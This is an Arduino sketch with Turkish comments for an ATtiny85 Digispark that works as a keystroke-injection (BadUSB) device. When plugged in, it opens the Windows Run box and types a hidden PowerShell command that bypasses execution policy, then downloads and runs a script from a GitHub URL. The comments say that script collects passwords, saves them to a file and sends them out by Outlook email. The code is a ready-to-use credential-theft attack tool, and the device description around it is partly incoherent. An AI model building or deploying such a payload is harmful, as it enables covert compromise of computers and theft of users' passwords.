// =====================================================================
//  ATtiny85 (Digispark) + Cormorant CTG-300 sifre okuyucu
//
//  Akis (PC tarafi, ATtiny85 hicbir sey bilmez):
//   1. ATtiny85 takilinca Win+R ile PowerShell acip c.ps1'i indirir,
//      calistirir ve klavyeyi programlar.
//   2. ATtiny85 Cormorant'e 3 okuma komutu girer (yukari/orta/asagi).
//      Cormorant her sifreyi ses olarak soyluyor ve sonda "bip" atiyor.
//   3. PowerShell klavye ardisikligini dinler: ayni karakter 2 kez
//      geliyorsa (bip) sifrenin son harfi, onceki karakterler sifre.
//      Ornegin Cormorant "a a a b" derse => sifre = "aab".
//   4. Bitince "Cormorant.txt" kaydeder, Outlook ile mail gonderir ve
//      masaustune kisayol (link) koyar.
//
//  HAFIZA COZUMU ("program storage / yer yok" hatasi):
//   - ATtiny85: 8KB flash, 512B RAM. Buyuk PowerShell kodu eskiden
//     sketch'in icindeydi ve yeri yetmiyordu.
//   - Cozum: kodun tamami GitHub'da c.ps1 olarak duruyor (bkz.
//     sketch_dec19a'daki yontem). ATtiny85 sadece kisa komutlari
//     klavye ile yaziyo; tum agirlik PC tarafinda.
//   - Boylece sketch %58 -> ~%10 flash kullanimina dustu.
//
//  KURULUM (bir kez):
//   1. GitHub'a c.ps1 dosyasini yukle:
//      https://raw.githubusercontent.com/KULLANICI/DEPO/main/c.ps1
//      (sketch_dec19a'daki p.ps1 ayni depo olabilir)
//   2. ATtiny85'i tak; islem bitince masaustune "Cormorant" kisayolunu
//      cift tikla.
// =====================================================================

#pragma GCC diagnostic ignored "-Wnarrowing"
#define LAYOUT_TURKISH            // Turkce Q klavye; include'dan ONCE olmali
#include "DigiKeyboard.h"

// ---------------- KULLANICI AYARLARI ------------------------------------
#define PS_URL    "https://raw.githubusercontent.com/unsalable/ddsadw/refs/heads/main/c.ps1"
#define OKUMA_SAYISI 3            // yukari + orta + asagi okuma
// -----------------------------------------------------------------------

#define USB_BEKLE     250   // Windows klavyeyi tanidiktan sonra (ms)
#define PENCERE_BEKLE 400   // Win+R penceresi acilana kadar (ms)
#define PS_BEKLE      3000  // PowerShell'in acilip c.ps1'i indirmesi (ms)
#define SES_BEKLE     2000  // Cormorant sesli okumasi icin (ms)
#define KOMUT_BEKLE   1200  // Okuma komutlari arasi (ms)

// ---------------- CORMORANT KOMUTLARI -----------------------------------
// 3 kez basinca cihaz listedeki tum kayitlari sesli okur, sonda bip atar.
// (Komut numaralari Cormorant modeline gore degisebilir - gerekirse dene)
const char KOMUT_YUKARI[] PROGMEM = "4333\r";
const char KOMUT_ORTA[]   PROGMEM = "6333\r";
const char KOMUT_ASAGI[]  PROGMEM = "8333\r";

// ---------------- ATtiny85'in yazacagi komutlar (PROGMEM - RAM harcamaz)
const char WINR_KOD[] PROGMEM = "powershell -w h -ep bypass -nop -c \"iwr -useb ";
const char URL_KOD[]  PROGMEM = PS_URL "\"";

// ---------------- HIZLI YAZIM -------------------------------------------
// Her harften sonra tus birakmayi beklemez; sadece ayni tus ust uste
// gelirse birakir. (Google_Ac projesindeki hizliYaz'in aynisi)
void hizliYaz(const char *p) {
  uint8_t onceki = 0;
  char c;
  while ((c = (char)pgm_read_byte(p++))) {
    uint8_t tus, mod = 0;
    if (c == '\n' || c == '\r') {
      tus = (uint8_t)KEY_ENTER;
    } else {
      uint8_t k = pgm_read_byte(keycodes_ascii + (c - 0x20));
      tus = DigiKeyboard.keycode_to_key(k);
      mod = DigiKeyboard.keycode_to_modifier(k);
    }
    if (tus == onceki) DigiKeyboard.sendKeyPress(0, 0);
    DigiKeyboard.sendKeyPress(tus, mod);
    onceki = tus;
  }
  DigiKeyboard.sendKeyPress(0, 0);   // hepsini birak
}

// ---------------- SETUP -------------------------------------------------
void setup() {
  // Windows'un klavyeyi tanimlamasini bekle
  while (!usbConfiguration) DigiKeyboard.delay(5);
  DigiKeyboard.delay(USB_BEKLE);

  // --- 1. PowerShell'i c.ps1 ile ac ---
  DigiKeyboard.sendKeyStroke(0);                    // ilk tus kaybolmasin
  DigiKeyboard.sendKeyStroke(KEY_R, MOD_GUI_LEFT);  // Win + R
  DigiKeyboard.delay(PENCERE_BEKLE);

  hizliYaz(WINR_KOD);
  hizliYaz(URL_KOD);

  DigiKeyboard.delay(200);
  DigiKeyboard.sendKeyStroke(KEY_ENTER);
  DigiKeyboard.sendKeyStroke(0);

  // PowerShell'in acilip scripti indirmesi ve klavyeyi hazirlamasi
  DigiKeyboard.delay(PS_BEKLE);

  // --- 2. Cormorant okuma komutlari ---
  for (uint8_t i = 0; i < OKUMA_SAYISI; i++) {
    DigiKeyboard.delay(KOMUT_BEKLE);   // onceki okumanin bitmesini bekle

    if (i == 0)      hizliYaz(KOMUT_YUKARI);
    else if (i == 1) hizliYaz(KOMUT_ORTA);
    else             hizliYaz(KOMUT_ASAGI);

    DigiKeyboard.delay(SES_BEKLE);     // Cormorant sesli okusun
  }

  // --- 3. PowerShell bitti mi kapatsin diye bir Enter + bitis sinyali ---
  DigiKeyboard.delay(1000);
  DigiKeyboard.sendKeyStroke(KEY_ENTER);
  DigiKeyboard.sendKeyStroke(0);
}

// ---------------- LOOP ---------------------------------------------------
void loop() {
  DigiKeyboard.delay(1000);   // bir kere calisir, sonra bekler
}